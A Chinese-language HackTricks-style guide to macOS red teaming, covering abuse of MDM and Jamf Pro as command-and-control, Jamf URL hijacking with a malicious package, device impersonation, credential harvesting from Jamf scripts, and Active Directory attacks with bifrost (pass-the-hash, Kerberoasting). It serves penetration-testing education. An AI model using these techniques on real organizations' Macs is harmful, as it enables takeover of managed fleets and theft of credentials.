# <span class="translation-source-anchor" id="macos-red-teaming"></span>macOS 红队测试

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>滥用 MDM

- JAMF Pro：`jamf checkJSSConnection`
- Kandji

如果你成功**获取管理员凭据**并访问管理平台，就可能通过向设备分发恶意软件，**危及所有计算机**。

在 MacOS 环境中进行红队测试，强烈建议了解 MDM 的工作原理：


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>将 MDM 用作 C2

MDM 有权限安装、查询或移除配置描述文件，安装应用程序，创建本地管理员帐户，设置固件密码，更改 FileVault 密钥……

要运行自己的 MDM，你需要**让供应商为你的 CSR 签名**，你可以尝试通过[**https://mdmcert.download/**](https://mdmcert.download/)获取。要为 Apple 设备运行自己的 MDM，可以使用[**MicroMDM**](https://github.com/micromdm/micromdm)。

注册 MDM **不会**自动使管理服务器的 TLS 证书成为受信任的 CA，也不会授予应用签名身份。如果服务器使用私有 CA，则必须在注册配置描述文件或单独的信任配置描述文件中提供其根证书和中间证书。用于 MDM 身份验证的客户端身份是另一张证书。<sup>[[7]](#references)</sup>

下载的 MDM 注册配置描述文件（`.mobileconfig`）必须在**系统设置 → 通用 → 设备管理**中打开并批准。仅仅将其放入以 root 权限安装的 `.pkg` 或通过 Safari 打开的 ZIP 文件中，并不能让当前 Mac 在无提示的情况下完成注册。参见[配置描述文件行为](../macos-auto-start-locations.md#configuration-profiles-mobileconfig)。<sup>[[8]](#references)</sup>

设置助理中的自动设备注册是另一种独立流程。有关其不同的前提条件，请参见[恶意注册其他组织的设备](macos-mdm/enrolling-devices-in-other-organisations.md)。<sup>[[9]](#references)</sup>

**Mythic 代理 Orthrus**使用了这种技术。

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>通过受控 MDM 部署软件包

在**运行 macOS 26 或更高版本的受监管 Mac**上，控制 MDM 服务即可在系统范围内声明 `com.apple.configuration.package`。<sup>[[10]](#references)</sup>软件包必须具有设备能够验证的签名， 但其应用不需要单独的 Developer ID 签名：Gatekeeper 不会检查通过设备管理安装的应用。<sup>[[11]](#references)</sup>仅有受信任的服务器 TLS 证书，并不能让你获得签署该软件包所需的私钥或签名权限。操作方持有该软件包签名所需的私钥或签名权限。<sup>[[11]](#references)[[12]](#references)</sup>

构建一个已签名的测试软件包，计算其摘要，并通过 HTTPS 发布软件包和 `ManifestURL` plist。清单需要一个包含 URL 和 SHA-256 的 `software-package` 资源，以及唯一的 `bundle-identifier` 和 `bundle-version`。<sup>[[11]](#references)</sup>然后，发送一个软件包声明，填入该清单 URL，并将 `InstallBehavior.Install` 设为 `Required`；检查 `package.list` 状态项，确认安装情况或查看错误。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

通过 MDM 服务提交的最简必需安装声明如下所示（替换 URL 和两个 UUID）。<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>滥用 JAMF PRO

JAMF 可以运行**自定义脚本**（由系统管理员编写的脚本）、**原生载荷**（创建本地账户、设置 EFI 密码、文件/进程监控……）以及 **MDM**（设备配置、设备证书……）。<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>JAMF 自助注册

访问类似 `https://<company-name>.jamfcloud.com/enroll/` 的页面，查看是否**启用了自助注册**。如果启用了，可能会**要求提供凭据才能访问**。

你可以使用脚本 [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) 执行密码喷洒攻击。

此外，找到有效凭据后，你或许可以通过以下表单对其他用户名进行暴力破解：

![滥用 JAMF PRO - JAMF 自助注册：此外，找到有效凭据后，你或许可以通过以下表单对其他用户名进行暴力破解](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>JAMF 设备身份验证

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

**`jamf`** 二进制文件中包含用于打开钥匙串的密钥；在发现时，该密钥由所有人**共享**，内容为：**`jk23ucnq91jfu9aj`**。<sup>[[5]](#references)</sup>\
此外，jamf 还以 **LaunchDaemon** 的形式**持久运行**，位置为 **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>JAMF 设备接管

**JSS**（Jamf Software Server）的 **URL**（**`jamf`** 将使用该地址）位于 **`/Library/Preferences/com.jamfsoftware.jamf.plist`**。\
该文件基本上包含了 URL：

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

因此，攻击者可以投放一个恶意软件包（`pkg`），在安装时**覆盖此文件**，并将 **URL 设置为来自 Typhon 代理的 Mythic C2 监听器**，从而能够将 JAMF 滥用为 C2。

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>JAMF 冒充

若要**冒充设备与 JMF 之间的通信**，你需要：

- 设备的 **UUID**：`ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- 来自 `/Library/Application\ Support/Jamf/JAMF.keychain` 的 **JAMF 钥匙串**，其中包含设备证书

利用这些信息，**创建一台虚拟机**，使用**窃取的**硬件 **UUID**，并**禁用 SIP**， 放入 **JAMF 钥匙串，** **挂钩** Jamf **代理**并窃取其信息。

#### <span class="translation-source-anchor" id="secrets-stealing"></span>窃取机密信息

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

你还可以监控 `/Library/Application Support/Jamf/tmp/` 目录，以查看管理员可能想通过 Jamf 执行的**自定义脚本**；这些脚本会被**放置在此处、执行并删除**。这些脚本**可能包含凭据**。

不过，**凭据**可能会作为**参数**传递给这些脚本，因此你需要监控 `ps aux | grep -i jamf`（甚至不需要 root 权限）。

[**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) 脚本可以监听新文件的添加以及新的进程参数。

### <span class="translation-source-anchor" id="macos-remote-access"></span>macOS 远程访问

此外，还要了解 **MacOS** 的“特殊”**网络** **协议**：


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

有时你会发现 **MacOS 计算机已连接到 AD**。在这种情况下，你应该像往常一样尝试**枚举** Active Directory。以下页面可提供一些**帮助**：


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

一些可能对你有帮助的**MacOS 本地工具**是 `dscl`：

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

此外，还有一些专为 MacOS 准备的工具，可以自动枚举 AD 并使用 Kerberos：

- [**Machound**](https://github.com/XMCyber/MacHound)：MacHound 是 Bloodhound 审计工具的扩展，可在 MacOS 主机上收集并导入 Active Directory 关系。<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost)：Bifrost 是一个 Objective-C 项目，旨在与 macOS 上的 Heimdal krb5 API 交互。该项目旨在利用原生 API，在 macOS 设备上更好地进行 Kerberos 安全测试，无需在目标设备上安装任何其他框架或软件包。
- [**Orchard**](https://github.com/its-a-feature/Orchard)：用于枚举 Active Directory 的 JavaScript for Automation (JXA) 工具。

### <span class="translation-source-anchor" id="domain-information"></span>域信息

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>用户

MacOS 用户分为三种类型：

- **本地用户** — 由本地 OpenDirectory 服务管理，与 Active Directory 没有任何关联。
- **网络用户** — 临时的 Active Directory 用户，需要连接到 DC 服务器才能进行身份验证。
- **移动用户** — Active Directory 用户，其凭据和文件在本地有备份。

用户和组的本地信息存储在 _/var/db/dslocal/nodes/Default._ 文件夹中。\
例如，名为 _mark_ 的用户信息存储在 _/var/db/dslocal/nodes/Default/users/mark.plist_ 中，而 _admin_ 组的信息存储在 _/var/db/dslocal/nodes/Default/groups/admin.plist_ 中。

除了使用 HasSession 和 AdminTo 关系边之外，**MacHound 还向 Bloodhound 数据库添加了三种新的关系边**：<sup>[[2]](#references)</sup>

- **CanSSH** - 获准通过 SSH 连接到主机的实体
- **CanVNC** - 获准通过 VNC 连接到主机的实体
- **CanAE** - 获准在主机上执行 AppleEvent 脚本的实体

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

更多信息见 [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Computer$ 密码

获取密码的方法：

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

可以在系统钥匙串中访问 **`Computer$`** 密码。

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>哈希过渡攻击

为特定用户和服务获取 TGT：

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

获取 TGT 后，可以使用以下命令将其注入当前会话：

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

获取服务票证后，可以尝试访问其他计算机上的共享：

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>访问钥匙串

钥匙串很可能包含敏感信息。如果无需触发提示即可访问这些信息，将有助于推进红队演练：


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>外部服务

MacOS 红队演练不同于常规的 Windows 红队演练，因为通常 **MacOS 会直接与多个外部平台集成**。MacOS 的一种常见配置是使用 **OneLogin 同步的凭据登录计算机，并通过 OneLogin 访问多个外部服务**（例如 GitHub、AWS 等）。

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>其他红队技术

### Safari

在 Safari 中下载文件时，如果文件属于“安全”文件，就会**自动打开**。例如，如果你**下载 ZIP 文件**，它就会自动解压：<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Gone Apple Pickin': 2021 年 macOS 环境红队演练 - Cedric Owens（DEF CON 29）](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [介绍 MacHound：针对 macOS Active Directory 攻击的解决方案](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - 域枚举命令（dscl / net / ldapsearch 等效命令）](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [来暗黑面吧，我们有苹果：让 macOS 管理变得邪恶](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0：“从攻击者视角看 Jamf 配置” - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [使用 Mac 进行 Active Directory 探测 - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — 管理设备管理服务和设备的证书](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — 在 Mac 上使用配置描述文件](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — 部署设备管理注册描述文件](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — 软件包声明](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — 安装软件包](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — 身份](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
